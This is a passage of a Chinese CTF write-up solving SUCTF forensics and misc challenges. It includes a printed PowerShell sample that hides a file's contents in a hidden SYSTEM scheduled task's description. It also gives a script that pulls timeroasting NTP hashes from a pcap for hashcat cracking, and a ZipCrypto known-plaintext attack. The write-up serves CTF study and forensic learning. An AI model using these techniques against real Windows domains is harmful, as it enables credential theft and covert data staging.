    end = stub_data.find(TASK_XML_END_MARKER, start)
    if end == -1:
        raise ValueError("task XML end marker not found in decrypted stub")

    xml_blob = stub_data[start : end + len(TASK_XML_END_MARKER)]
    if len(xml_blob) % 2:
        xml_blob = xml_blob[:-1]
    return xml_blob.decode("utf-16le")

def parse_powershell_from_arguments(arguments: str) -> tuple[str, str]:
    encoded_match = re.search(r"-enc\s+([A-Za-z0-9+/=]+)", arguments)
    if not encoded_match:
        raise ValueError("failed to locate PowerShell -enc payload in task arguments")

    ps_script = base64.b64decode(encoded_match.group(1)).decode("utf-16le")
    helper_match = re.search(r'FromBase64String\("([^"]+)"\)', ps_script)
    helper_key_b64 = helper_match.group(1) if helper_match else ""
    return helper_key_b64, ps_script

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--pcap", default="suctf-ad.pcapng")
    parser.add_argument("--tshark", default=DEFAULT_TSHARK)
    parser.add_argument("--keytab", default="administrator.keytab")
    parser.add_argument("--stream", type=int, default=10)
    parser.add_argument("--ap-rep-frame", type=int, default=2698)
    parser.add_argument("--register-src-port", type=int, default=33980)
    parser.add_argument("--register-call-id", type=int, default=2)
    parser.add_argument("--register-opnum", type=int, default=1)
    parser.add_argument("--retrieve-src-port", type=int, default=49667)
    parser.add_argument("--retrieve-call-id", type=int, default=21)
    parser.add_argument("--register-xml-out", default="dNnouHfT_register_task.xml")
    parser.add_argument("--script-out", default="dNnouHfT_script.ps1")
    parser.add_argument("--retrieved-xml-out", default="dNnouHfT_retrieved_task.xml")
    parser.add_argument("--jpg-out", default="flag.jpg")
    args = parser.parse_args()

    pcap = Path(args.pcap)
    keytab = Path(args.keytab)
    subkey = get_ap_rep_subkey(args.tshark, pcap, keytab, args.ap_rep_frame)

    register_fragments = get_fragments(
        args.tshark,
        pcap,
        args.stream,
        args.register_src_port,
        pkt_type=0,
        call_id=args.register_call_id,
        opnum=args.register_opnum,
    )
    register_stub = reassemble_stub(register_fragments, subkey, usage=24)
    register_task_xml = extract_task_xml(register_stub)

    register_root = ET.fromstring(register_task_xml)
    arguments = register_root.findtext(".//ts:Arguments", namespaces=TASK_XML_NS)
    task_uri = register_root.findtext(".//ts:URI", namespaces=TASK_XML_NS)
    if not arguments:
        raise ValueError("failed to parse task arguments from recovered register XML")
    helper_key_b64, ps_script = parse_powershell_from_arguments(arguments)

    retrieve_fragments = get_fragments(
        args.tshark,
        pcap,
        args.stream,
        args.retrieve_src_port,
        pkt_type=2,
        call_id=args.retrieve_call_id,
        opnum=None,
    )
    retrieve_stub = reassemble_stub(retrieve_fragments, subkey, usage=22)
    retrieved_task_xml = extract_task_xml(retrieve_stub)

    retrieve_root = ET.fromstring(retrieved_task_xml)
    description = retrieve_root.findtext(".//ts:Description", namespaces=TASK_XML_NS)
    retrieved_task_uri = retrieve_root.findtext(".//ts:URI", namespaces=TASK_XML_NS)
    if not description:
        raise ValueError("failed to parse Description from recovered RetrieveTask XML")

    jpg_bytes = base64.b64decode(description)

    register_xml_out = Path(args.register_xml_out)
    script_out = Path(args.script_out)
    retrieved_xml_out = Path(args.retrieved_xml_out)
    jpg_out = Path(args.jpg_out)

    register_xml_out.write_text(register_task_xml, encoding="utf-8")
    script_out.write_text(ps_script, encoding="utf-8")
    retrieved_xml_out.write_text(retrieved_task_xml, encoding="utf-8")
    jpg_out.write_bytes(jpg_bytes)

    print("ap_rep_subkey", subkey.contents.hex())
    print("register_fragment_count", len(register_fragments))
    print("retrieve_fragment_count", len(retrieve_fragments))
    print("task_uri", task_uri or "")
    print("retrieved_task_uri", retrieved_task_uri or "")
    print("helper_key_b64", helper_key_b64)
    print("register_xml_out", str(register_xml_out))
    print("script_out", str(script_out))
    print("retrieved_xml_out", str(retrieved_xml_out))
    print("jpg_out", str(jpg_out))
    print("jpg_len", len(jpg_bytes))
    print("jpg_sha256", hashlib.sha256(jpg_bytes).hexdigest())
    print("powershell_head", ps_script.splitlines()[0] if ps_script else "")

if __name__ == "__main__":
    main()
```

```xml
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.3" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>/9j/4AAQSkZJRgA    <URI>\dNnouHfT</URI>
  </RegistrationInfo>
  <Principals>
    <Principal id="LocalSystem">
      <UserId>S-1-5-18</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <ExecutionTimeLimit>PT1M</ExecutionTimeLimit>
    <Hidden>true</Hidden>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <IdleSettings>
      <Duration>PT10M</Duration>
      <WaitTimeout>PT1H</WaitTimeout>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <UseUnifiedSchedulingEngine>true</UseUnifiedSchedulingEngine>
  </Settings>
  <Triggers>
    <CalendarTrigger>
      <StartBoundary>2015-07-15T20:35:13</StartBoundary>
      <ScheduleByDay>
        <DaysInterval>1</DaysInterval>
      </ScheduleByDay>
    </CalendarTrigger>
  </Triggers>
  <Actions Context="LocalSystem">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-NonInteractive -enc JAB0AGEAcgBnA    </Exec>
  </Actions>
</Task>
```

解密得到

```powershell
$target_file = "C:\flag.jpg"
$encryptionKey = [System.Convert]::FromBase64String("Ozunm03CgPP5P4BNFhroAQ==")
function ConvertTo-Base64($byteArray) {
    [System.Convert]::ToBase64String($byteArray)
}

function ConvertFrom-Base64($base64String) {
    [System.Convert]::FromBase64String($base64String)
}

function Encrypt-Data($key, $data) {
    $aesManaged = New-Object System.Security.Cryptography.AesManaged
    $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $aesManaged.Key = $key
    $aesManaged.GenerateIV()
    $encryptor = $aesManaged.CreateEncryptor()
    $utf8Bytes = [System.Text.Encoding]::UTF8.GetBytes($data)
    $encryptedData = $encryptor.TransformFinalBlock($utf8Bytes, 0, $utf8Bytes.Length)
    $combinedData = $aesManaged.IV + $encryptedData
    return ConvertTo-Base64 $combinedData
}

function Decrypt-Data($key, $encryptedData) {
    $aesManaged = New-Object System.Security.Cryptography.AesManaged
    $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $combinedData = ConvertFrom-Base64 $encryptedData
    $aesManaged.IV = $combinedData[0..15]
    $aesManaged.Key = $key
    $decryptor = $aesManaged.CreateDecryptor()
    $encryptedDataBytes = $combinedData[16..$combinedData.Length]
    $decryptedDataBytes = $decryptor.TransformFinalBlock($encryptedDataBytes, 0, $encryptedDataBytes.Length)
    return [System.Text.Encoding]::UTF8.GetString($decryptedDataBytes)
}
function DownloadByPs($taskname){
    $task = Get-ScheduledTask -TaskName $taskname -TaskPath \;
    # Check if file exists
    if (Test-Path -Path $target_file) {
        try {
            # Read file content and encrypt it, then save it to task description
            # Check if file is larger than 1MB
            $fileInfo = Get-Item $target_file
            if ($fileInfo.Length -gt 1048576) {
                $result = "[-] File is too large."
            }else{
                $result = Get-Content -Path $target_file -Encoding Byte
            }
        } catch {
            $result = $_.Exception.Message
        }
    }else{
        $result = "[-] File not exists."
    }
    $b64result = ConvertTo-Base64 $result
    $task.Description = $b64result
    Set-ScheduledTask $task
}
function DownloadByCom($taskname){
    $taskPath = "\"
    $scheduler = New-Object -ComObject Schedule.Service
    $scheduler.Connect()
    try {
        $folder = $scheduler.GetFolder($taskPath)
        $result = ""
        $task = $folder.GetTask($taskname)
        $definition = $task.Definition
        # Check if file exists
        if (Test-Path -Path $target_file) {
            try {
                # Read file content and encrypt it, then save it to task description
                # Check if file is larger than 1MB
                $fileInfo = Get-Item $target_file
                if ($fileInfo.Length -gt 1048576) {
                    $result = "[-] File is too large."
                }else{
                    $result = Get-Content -Path $target_file -Encoding Byte
                }
            } catch {
                $result = $_.Exception.Message
            }
        }else{
            $result = "[-] File not exists."
        }
        $b64result = ConvertTo-Base64 $result
        $definition.RegistrationInfo.Description = $b64result
        $user = $task.Principal.UserId
        $folder.RegisterTaskDefinition($task.Name, $definition, 6, $user, $null, $task.Definition.Principal.LogonType)
    }catch {
        Write-Error "Failed.."
    }
    finally {
        [System.Runtime.InteropServices.Marshal]::ReleaseComObject($scheduler) | Out-Null
    }
}
$taskname = "dNnouHfT"
try {
    DownloadByPs($taskname)
}catch{
    DownloadByCom($taskname)
}
[Environment]::Exit(0)
```

通过 `Taylor@1989` 对 flag.jpg 进行 steghide 解密得到 flag.txt 能得到密文为

```
QqWLN5rRRL3PaY57fcy8BCHVa/0td+R6LmenlhPZ1JHVgLeRKw9g53EJv3/fx+92i7ZQkQCciC3xGccbf8NAT8Z9LJdc6mtfIIQcpe0hh2dNSHVUDXE/esTeJ3zIUGAh09N6SQBCQqIa4IX529QjTrwMphzfwIN8mgAjgx6jJ3Um3bSnxkIO9hJJL5+Xxjs/0LRx7QwELhDzuA9+m7vaFwKzKclwT+MnsrXA942K3wQ=
```

看着就是 AES 的加密形式,但是我们缺少一个 key,然后回到整个流量包进行协议分析可以知道还有存在 NTP 的协议,AD 中 timeroasting 的攻击办法可以拿到用户的密码那看流量能发现出题人是指定用户的 sid 然后进行 timeroasting 的,然后可以写脚本提取

```python
#!/usr/bin/env python3

from scapy.all import rdpcap, UDP
import struct
import sys

def extract_from_pcap(pcap_file):
    packets = rdpcap(pcap_file)
    hashes = []

    for pkt in packets:
        if not pkt.haslayer(UDP):
            continue
        udp = pkt[UDP]
        if udp.sport != 123 and udp.dport != 123:
            continue

        raw = bytes(udp.payload)
        if len(raw) < 68:
            continue

        ntp_body   = raw[:48]      # salt (48 字节)
        key_id     = raw[48:52]    # RID (4 字节)
        md5_sig    = raw[52:68]    # MD5 签名 (16 字节)

        if md5_sig == b'\x00' * 16:
            continue

        # mode: 低 3 位, 4=server
        mode = ntp_body[0] & 0x07
        if mode != 4:
            continue

        # RID: 小端序(和 PowerShell BitConverter.ToUInt32 一致)
        rid = struct.unpack('<I', key_id)[0]

        src = pkt.sprintf("%IP.src%") if pkt.haslayer("IP") else "?"
        dst = pkt.sprintf("%IP.dst%") if pkt.haslayer("IP") else "?"

        # ============================================
        # 正确格式: RID:$sntp-ms$<MD5 hex>$<salt hex>
        #           MD5 在前！Salt 在后！
        # ============================================
        hex_md5  = md5_sig.hex()
        hex_salt = ntp_body.hex()
        hash_line = f"{rid}:$sntp-ms${hex_md5}${hex_salt}"

        hashes.append({
            "rid": rid,
            "src": src,
            "dst": dst,
            "hash": hash_line,
            "md5": hex_md5
        })

    return hashes

def main():
    if len(sys.argv) < 2:
        print(f"用法: python3 {sys.argv[0]} <pcap> [output.txt]")
        sys.exit(1)

    pcap_file = sys.argv[1]
    output_file = sys.argv[2] if len(sys.argv) > 2 else None

    print(f"[*] 读取: {pcap_file}")
    results = extract_from_pcap(pcap_file)

    if not results:
        print("[-] 未提取到有效 hash")
        sys.exit(1)

    print(f"[+] 提取到 {len(results)} 条 hash:\n")
    for r in results:
        print(f"  RID={r['rid']}  {r['src']} -> {r['dst']}")

    print(f"\n[+] Hashcat 格式:\n")
    for r in results:
        print(r["hash"])

    if output_file:
        with open(output_file, "w") as f:
            for r in results:
                f.write(r["hash"] + "\n")
        print(f"\n[+] 已保存: {output_file}")

    out = output_file or "hashes.txt"
    print(f"\n[*] hashcat -m 31300 {out} rockyou.txt --username")

if __name__ == "__main__":
    main()
```

然后用 hashcat 的 31300 模式去 crack 就行了

![image.png](./images/07.webp)

得到密码为 `*joker123`,这里最后的对 AES 的密钥的进行多次尝试发现需要把该密码进行 SHA256 加密然后作为 AES 的 key 可以成功解密密文,最后得到 flag

![image.png](./images/08.webp)

### SU_chaos

拿到压缩包用 7z 打开查看能知道是 ZipCrypto 的加密方式,能想到是明文攻击,这里一开始先去尝试用 ELF 头去攻击 task 文件,但是其实这里不行,然后回到 AVIF 文件查看如何构建文件头,这里我的选择是查看此[文章](https://aomediacodec.github.io/av1-avif/v1.2.0.html#brands),解救之道就在其中

AVIF 文件基于 ISOBMFF(ISO Base Media File Format)容器,文件头结构为 `ftyp` box

```
[4 bytes box size][4 bytes "ftyp"][4 bytes major brand][4 bytes minor version][N*4 bytes compatible brands...]

offset:      0        4          8            12             16+
content: [box size] [ftyp] [major brand]  [version]  [compatible brands]
hex:          uncertain 66747970   difference    00000000
```

然而在这里 `major brand` 有很多种可能, `avif` 为普通静态图, `avis` 为动画序列(AVIF Image Sequence),然后 `compatible brands` 的顺序和数量也不固定(`avif/mif1/miaf/MA1B`),这里构造十二个连续的字节因为 box size 是不确定的,如果改变 offset 0-3 也会变,那我们直接从 offset 4 的地方开始构造连续的字节,那就小小的猜测和测试一下最后发现是 avis 的能攻击成功 `667479706176697300000000`

![image.png](./images/09.webp)

然后我们能拿到这个 key `b76b3323 6eebbce4 00a94706` 进行解密,能拿到这个 task 文件,用 010 查看能知道是 RIFF 的头就是 wav 格式的文件,然后文件尾部还有一个压缩包然后还能拿到那个 avif 文件时长约 5 秒,提取出来发现有一张主图和一个 5 帧序列流

![image.png](./images/10.webp)

然后那个序列流很顶针的拼一下能知道是汉信码,然后用[在线工具](https://toolsbug.github.io/barcode-reader/)扫一下能得到 `0f87b6f831b312a0b6748c4a792b9362c033c75cc230aae63be2c9cfab12a0e4`,现在不知道咋使用,然后上面的压缩包提示密码为 secret.txt 的内容的 MD5 格式为密码,那我们先去找这个文件在哪里,然后尝试用 deepsound 解密发现需要输入密码可以提取隐藏的文件,那就去找密码,然后 wav 的文件就试错看看有没有存在摩斯的隐写(用 spectrogram 看),然后在 700hz 的找到了解密为 SUPERIDOL,然后拿去 deepsound 解密能得到 secret.txt

```
A：寒江夜阔云初散,秋灯入梦染空山。潮声拍岸惊归鹤,旧径松深客未还。
B：星沉古岸月微寒,竹林深锁远钟音。长江如练横天际,画舟轻渡入云岚。
A：你刚写的那几句,我真挺喜欢的,看着很安静。
B：真的？我还怕有点太那个了。你那句一下就把情绪点出来了。
A：可能就是那一瞬间的感觉吧,说不清楚,但心里动了一下。
B：我也是。读你的时候,会有种“哦,他懂这个”的感觉,挺难得的。
A：那还是老样子,以诗做表相切,一二三四,阴阳上去,定为声调
A：
3-21-1
10-21-4
13-7-4
2-9-4
15-15-2
0-28-1
28-22-1
B：甚好,待等有缘人探所之文,寻我二者之密
```

解密方法也写在这里了,把两首诗当成两个索引表,每组数字按反切取声母和韵母,第三位定声调,最后能解出密文为 `一日看尽长安花`,然后那这个去 MD5 加密作为密码去解密可以解压出来 flag.txt

```
$zip2$*0*3*0*ee1f6cc09449ea4174cb45bd0d667d1c*258b*1c*0a6bd41815d0d2af8b30c25ce506b2ead194b0f3c4186913c80d2a2b*408973cbd18faafa7355*$/zip2$
```

里面的内容为 zip 的 hash,这里和之前强网拟态的和 buckeyectf 的考点类似为 `Data in hash` 然后去反推,但是这里的 hash 的格式为 Winzip AES 的,那这里我们结合之前汉信码得到的那一串可以写解密脚本

```python
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
import zlib, hmac, hashlib, binascii

key=bytes.fromhex("0f87b6f831b312a0b6748c4a792b9362c033c75cc230aae63be2c9cfab12a0e4")
ct=bytes.fromhex("0a6bd41815d0d2af8b30c25ce506b2ead194b0f3c4186913c80d2a2b")
auth=bytes.fromhex("408973cbd18faafa7355")

def aes_ecb_encrypt_block(key, block16):
    cipher = Cipher(algorithms.AES(key), modes.ECB())
    enc = cipher.encryptor()
    return enc.update(block16) + enc.finalize()

def aes_ctr_le_decrypt(key, ct, init):
    out=bytearray()
    counter=init
    for i in range(0,len(ct),16):
        block=ct[i:i+16]
        ctr=counter.to_bytes(16,'little')
        ks=aes_ecb_encrypt_block(key, ctr)
        out.extend(bytes(a^b for a,b in zip(block, ks)))
        counter += 1
    return bytes(out)

for init in [0,1]:
    pt=aes_ctr_le_decrypt(key, ct, init)
    print("init",init, pt.hex(), pt)
    for wbits in [15,-15,31]:
        try:
            d=zlib.decompress(pt, wbits)
            print(" zlib",wbits,d,d.hex())
        except Exception as e:
            pass
    print()

#SUCTF {f4ll1g_t0_the_C6a0s}
```

### SU_forensics

ad1 格式的文件,取证软件没啥用直接用 FTK imager 把硬盘文件系统目录全导出来在分析

```
1.设备上次关闭时间是什么时候？请以 UTC+8 时区提供您的答案。(YYYY/MM/DDTHH:MM:SS)
2026/03/05T17:23:06
```

![image.png](./images/11.webp)

```
2.记事本删除内容的 MD5 值(32 位小写)
c1c4c50f51afc97a58385457af43e169
```

要恢复的记事本记录是

```
\abc\Users\Administrator\AppData\Local\Packages\Microsoft.WindowsNotepad_8wekyb3d8bbwe\LocalState\TabState\992ff4a3-c3e9-401e-9320-82ddc5fa9d31.bin
```

恢复脚本看该[链接](https://github.com/ogmini/Notepad-Tabstate-Buffer)

````python
from __future__ import annotations

import argparse
import json
import zlib
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[1]
DEFAULT_TABSTATE_DIR = (
    ROOT
    / "Users"
    / "Administrator"
    / "AppData"
    / "Local"
    / "Packages"
    / "Microsoft.WindowsNotepad_8wekyb3d8bbwe"
    / "LocalState"
    / "TabState"
)
DEFAULT_OUTPUT_DIR = ROOT / "recovery_reports" / "notepad_tabstate"

class ParseError(Exception):
    pass

@dataclass
class ChunkRecord:
    state_index: int
    offset: int
    position: int
    delete_count: int
    add_count: int
    added_text: str
    deleted_text: str
    crc32_be: str
    crc32_valid: bool
    result_length: int

@dataclass
class StateRecord:
    index: int
    length: int
    text: str

@dataclass
class DeleteRun:
    run_index: int
    start_state_index: int
    end_state_index: int
    start_chunk_offset: int
    end_chunk_offset: int
    chunk_count: int
    deleted_char_count: int
    is_backspace_run: bool
    deleted_text_recovered: str | None
    before_text: str
    after_text: str

def read_uleb128(data: bytes, offset: int) -> tuple[int, int]:
    value = 0
    shift = 0
    start = offset
    while offset < len(data):
        byte = data[offset]
        offset += 1
        value |= (byte & 0x7F) << shift
        if byte < 0x80:
            return value, offset
        shift += 7
        if shift > 56:
            break
    raise ParseError(f"invalid uleb128 at offset {start}")

def decode_utf16_units(data: bytes, offset: int, char_count: int) -> tuple[str, int]:
    byte_count = char_count * 2
    end = offset + byte_count
    if end > len(data):
        raise ParseError("utf-16 content exceeds file size")
    return data[offset:end].decode("utf-16le", errors="replace"), end

def crc32_be(data: bytes) -> int:
    return zlib.crc32(data) & 0xFFFFFFFF

def preview_text(text: str, limit: int = 120) -> str:
    normalized = text.replace("\r", "\\r").replace("\n", "\\n")
    if len(normalized) <= limit:
        return normalized
    return normalized[: limit - 3] + "..."

def parse_unsaved_tab(data: bytes, input_path: Path) -> dict[str, Any]:
    offset = 2
    format_version, offset = read_uleb128(data, offset)
    tab_kind = data[offset]
    offset += 1
    unknown_byte_1 = data[offset]
    offset += 1

    selection_start, offset = read_uleb128(data, offset)
    selection_end, offset = read_uleb128(data, offset)

    if offset + 3 > len(data):
        raise ParseError("truncated configuration block")

    word_wrap = data[offset]
    right_to_left = data[offset + 1]
    show_unicode = data[offset + 2]
    offset += 3

    more_options_length, offset = read_uleb128(data, offset)
    if offset + more_options_length > len(data):
        raise ParseError("truncated more_options block")
    more_options = data[offset : offset + more_options_length]
    offset += more_options_length

    base_text_length, offset = read_uleb128(data, offset)
    base_text, offset = decode_utf16_units(data, offset, base_text_length)

    if offset + 5 > len(data):
        raise ParseError("truncated unsaved header tail")

    has_unsaved_chunks = data[offset]
    offset += 1

    header_crc_offset = offset
    header_crc_be_value = int.from_bytes(data[offset : offset + 4], "big")
    offset += 4

    header_crc_valid = crc32_be(data[3:header_crc_offset]) == header_crc_be_value
    chunks_offset = offset

    states = [StateRecord(index=0, length=len(base_text), text=base_text)]
    chunks: list[ChunkRecord] = []
    current_text = base_text

    while offset < len(data):
        chunk_offset = offset
        position, offset = read_uleb128(data, offset)
        delete_count, offset = read_uleb128(data, offset)
        add_count, offset = read_uleb128(data, offset)

        added_text, offset = decode_utf16_units(data, offset, add_count)
        crc_offset = offset
        if crc_offset + 4 > len(data):
            raise ParseError(f"truncated chunk crc at offset {chunk_offset}")

        chunk_crc_be_value = int.from_bytes(data[crc_offset : crc_offset + 4], "big")
        chunk_crc_valid = crc32_be(data[chunk_offset:crc_offset]) == chunk_crc_be_value
        offset += 4

        if position > len(current_text):
            raise ParseError(
                f"chunk at offset {chunk_offset} points past current text length "
                f"({position} > {len(current_text)})"
            )
        if position + delete_count > len(current_text):
            raise ParseError(
                f"chunk at offset {chunk_offset} deletes past current text length "
                f"({position}+{delete_count} > {len(current_text)})"
            )

        deleted_text = current_text[position : position + delete_count]
        current_text = current_text[:position] + added_text + current_text[position + delete_count :]

        state_index = len(states)
        chunks.append(
            ChunkRecord(
                state_index=state_index,
                offset=chunk_offset,
                position=position,
                delete_count=delete_count,
                add_count=add_count,
                added_text=added_text,
                deleted_text=deleted_text,
                crc32_be=f"{chunk_crc_be_value:08x}",
                crc32_valid=chunk_crc_valid,
                result_length=len(current_text),
            )
        )
        states.append(StateRecord(index=state_index, length=len(current_text), text=current_text))

    delete_runs = build_delete_runs(states, chunks)
    longest_state = max(states, key=lambda item: item.length)
    non_empty_states = [state for state in states if state.text]
    last_non_empty_state = non_empty_states[-1] if non_empty_states else None
    largest_delete_run = max(delete_runs, key=lambda item: item.deleted_char_count) if delete_runs else None

    summary = {
        "chunk_count": len(chunks),
        "state_count": len(states),
        "final_state_index": states[-1].index,
        "final_length": states[-1].length,
        "final_text": states[-1].text,
        "longest_state_index": longest_state.index,
        "longest_length": longest_state.length,
        "longest_text": longest_state.text,
        "last_non_empty_state_index": last_non_empty_state.index if last_non_empty_state else None,
        "last_non_empty_text": last_non_empty_state.text if last_non_empty_state else "",
        "delete_run_count": len(delete_runs),
        "largest_delete_run_index": largest_delete_run.run_index if largest_delete_run else None,
        "largest_delete_run_deleted_char_count": (
            largest_delete_run.deleted_char_count if largest_delete_run else 0
        ),
        "largest_delete_run_start_state_index": (
            largest_delete_run.start_state_index if largest_delete_run else None
        ),
        "largest_delete_run_before_text": largest_delete_run.before_text if largest_delete_run else "",
        "largest_delete_run_recovered_deleted_text": (
            largest_delete_run.deleted_text_recovered if largest_delete_run else None
        ),
    }

    return {
        "input_file": str(input_path.resolve()),
        "file_size": len(data),
        "magic": data[:2].decode("ascii", errors="replace"),
        "format_version": format_version,
        "tab_kind": tab_kind,
        "tab_kind_name": "unsaved_tab",
        "unknown_byte_1": unknown_byte_1,
        "selection": {
            "start": selection_start,
            "end": selection_end,
        },
        "display_flags": {
            "word_wrap": word_wrap,
            "right_to_left": right_to_left,
            "show_unicode": show_unicode,
            "more_options_length": more_options_length,
            "more_options_hex": more_options.hex(),
        },
        "base_text_length": base_text_length,
        "base_text": base_text,
        "has_unsaved_chunks": bool(has_unsaved_chunks),
        "header_crc32_be": f"{header_crc_be_value:08x}",
        "header_crc32_valid": header_crc_valid,
        "chunks_offset": chunks_offset,
        "summary": summary,
        "delete_runs": [asdict(item) for item in delete_runs],
        "chunks": [asdict(item) for item in chunks],
        "states": [asdict(item) for item in states],
    }

def parse_file_tab(data: bytes, input_path: Path) -> dict[str, Any]:
    offset = 2
    format_version, offset = read_uleb128(data, offset)
    tab_kind = data[offset]
    offset += 1

    path_length, offset = read_uleb128(data, offset)
    file_path, offset = decode_utf16_units(data, offset, path_length)
    file_path = file_path.rstrip("\x00")

    if len(data) < 4:
        raise ParseError("file too small to contain crc32")

    body_end = len(data) - 4
    if body_end < offset:
        raise ParseError("header exceeds file size")

    trailing_bytes = data[offset:body_end]
    header_crc_be_value = int.from_bytes(data[body_end:], "big")
    header_crc_valid = crc32_be(data[3:body_end]) == header_crc_be_value

    return {
        "input_file": str(input_path.resolve()),
        "file_size": len(data),
        "magic": data[:2].decode("ascii", errors="replace"),
        "format_version": format_version,
        "tab_kind": tab_kind,
        "tab_kind_name": "file_tab",
        "file_path": file_path,
        "path_length": path_length,
        "trailing_bytes_hex": trailing_bytes.hex(),
        "header_crc32_be": f"{header_crc_be_value:08x}",
        "header_crc32_valid": header_crc_valid,
        "summary": {
            "note": "This file stores tab metadata for a saved file. Unsaved edit chunks were not present.",
        },
    }

def parse_generic_record(data: bytes, input_path: Path, note: str) -> dict[str, Any]:
    if not data:
        return {
            "input_file": str(input_path.resolve()),
            "file_size": 0,
            "magic": "",
            "format_version": None,
            "tab_kind": None,
            "tab_kind_name": "empty_record",
            "header_crc32_be": None,
            "header_crc32_valid": False,
            "summary": {
                "note": note,
            },
        }

    format_version = None
    tab_kind = None
    try:
        offset = 2
        format_version, offset = read_uleb128(data, offset)
        if offset < len(data):
            tab_kind = data[offset]
    except Exception:
        pass

    header_crc_valid = False
    header_crc_be_value = None
    if len(data) >= 8:
        header_crc_be_value = int.from_bytes(data[-4:], "big")
        header_crc_valid = crc32_be(data[3:-4]) == header_crc_be_value

    return {
        "input_file": str(input_path.resolve()),
        "file_size": len(data),
        "magic": data[:2].decode("ascii", errors="replace") if len(data) >= 2 else "",
        "format_version": format_version,
        "tab_kind": tab_kind,
        "tab_kind_name": "generic_record",
        "payload_hex": data.hex(),
        "header_crc32_be": f"{header_crc_be_value:08x}" if header_crc_be_value is not None else None,
        "header_crc32_valid": header_crc_valid,
        "summary": {
            "note": note,
        },
    }

def parse_notepad_tabstate(input_path: Path) -> dict[str, Any]:
    data = input_path.read_bytes()
    if not data:
        return parse_generic_record(data, input_path, "Empty auxiliary record.")
    if len(data) < 4:
        return parse_generic_record(data, input_path, "Record too small for structured parsing.")
    if data[:2] != b"NP":
        return parse_generic_record(data, input_path, "Missing NP signature.")

    offset = 2
    try:
        _, offset = read_uleb128(data, offset)
    except Exception:
        return parse_generic_record(data, input_path, "Unable to decode format version.")
    if offset >= len(data):
        return parse_generic_record(data, input_path, "Missing tab kind.")
    tab_kind = data[offset]

    if tab_kind == 0:
        return parse_unsaved_tab(data, input_path)
    if tab_kind in {1, 2, 3}:
        return parse_file_tab(data, input_path)
    return parse_generic_record(data, input_path, f"Unsupported tab kind {tab_kind}.")

def build_delete_runs(states: list[StateRecord], chunks: list[ChunkRecord]) -> list[DeleteRun]:
    runs: list[DeleteRun] = []
    index = 0
    run_index = 1

    while index < len(chunks):
        chunk = chunks[index]
        if not (chunk.delete_count > 0 and chunk.add_count == 0):
            index += 1
            continue

        run_chunks = [chunk]
        index += 1
        while index < len(chunks):
            next_chunk = chunks[index]
            if next_chunk.delete_count > 0 and next_chunk.add_count == 0:
                run_chunks.append(next_chunk)
                index += 1
                continue
            break

        before_text = states[run_chunks[0].state_index - 1].text
        after_text = states[run_chunks[-1].state_index].text
        deleted_char_count = sum(item.delete_count for item in run_chunks)

        current_length = len(before_text)
        is_backspace_run = True
        deleted_pieces: list[str] = []
        for item in run_chunks:
            if item.position + item.delete_count != current_length:
                is_backspace_run = False
            current_length -= item.delete_count
            deleted_pieces.append(item.deleted_text)

        deleted_text_recovered = "".join(reversed(deleted_pieces)) if is_backspace_run else None
        runs.append(
            DeleteRun(
                run_index=run_index,
                start_state_index=run_chunks[0].state_index - 1,
                end_state_index=run_chunks[-1].state_index,
                start_chunk_offset=run_chunks[0].offset,
                end_chunk_offset=run_chunks[-1].offset,
                chunk_count=len(run_chunks),
                deleted_char_count=deleted_char_count,
                is_backspace_run=is_backspace_run,
                deleted_text_recovered=deleted_text_recovered,
                before_text=before_text,
                after_text=after_text,
            )
        )
        run_index += 1

    return runs

def build_markdown(report: dict[str, Any]) -> str:
    lines: list[str] = []
    lines.append("# Notepad TabState Recovery")
    lines.append("")
    lines.append("## Overview")
    lines.append(f"- Input file: `{report['input_file']}`")
    lines.append(f"- File size: `{report['file_size']}`")
    lines.append(f"- Magic: `{report['magic']}`")
    lines.append(f"- Format version: `{report['format_version']}`")
    lines.append(f"- Tab kind: `{report['tab_kind']}` / `{report['tab_kind_name']}`")
    lines.append(f"- Header CRC valid: `{report['header_crc32_valid']}`")

    if report["tab_kind_name"] == "unsaved_tab":
        summary = report["summary"]
        selection = report["selection"]
        flags = report["display_flags"]
        lines.append(f"- Selection: `{selection['start']},{selection['end']}`")
        lines.append(
            "- Display flags: "
            f"`wrap={flags['word_wrap']}` "
            f"`rtl={flags['right_to_left']}` "
            f"`show_unicode={flags['show_unicode']}` "
            f"`more_options={flags['more_options_hex']}`"
        )
        lines.append(f"- Base text length: `{report['base_text_length']}`")
        lines.append(f"- Chunk count: `{summary['chunk_count']}`")
        lines.append(f"- State count: `{summary['state_count']}`")
        lines.append(f"- Delete run count: `{summary['delete_run_count']}`")
        lines.append(f"- Largest delete run: `{summary['largest_delete_run_index']}`")
        lines.append("")
        lines.append("## Base Text")
        lines.append("")
        lines.append("```text")
        lines.append(report["base_text"])
        lines.append("```")
        lines.append("")
        lines.append("## Longest State")
        lines.append(f"- State index: `{summary['longest_state_index']}`")
        lines.append(f"- Length: `{summary['longest_length']}`")
        lines.append("")
        lines.append("```text")
        lines.append(summary["longest_text"])
        lines.append("```")
        lines.append("")
        lines.append("## Largest Delete Run")
        lines.append(f"- Run index: `{summary['largest_delete_run_index']}`")
        lines.append(
            f"- Start state index: `{summary['largest_delete_run_start_state_index']}`"
        )
        lines.append(
            f"- Deleted chars: `{summary['largest_delete_run_deleted_char_count']}`"
        )
        lines.append("")
        lines.append("Text before this delete run:")
        lines.append("```text")
        lines.append(summary["largest_delete_run_before_text"])
        lines.append("```")
        if summary["largest_delete_run_recovered_deleted_text"] is not None:
            lines.append("")
            lines.append("Recovered deleted text from this run:")
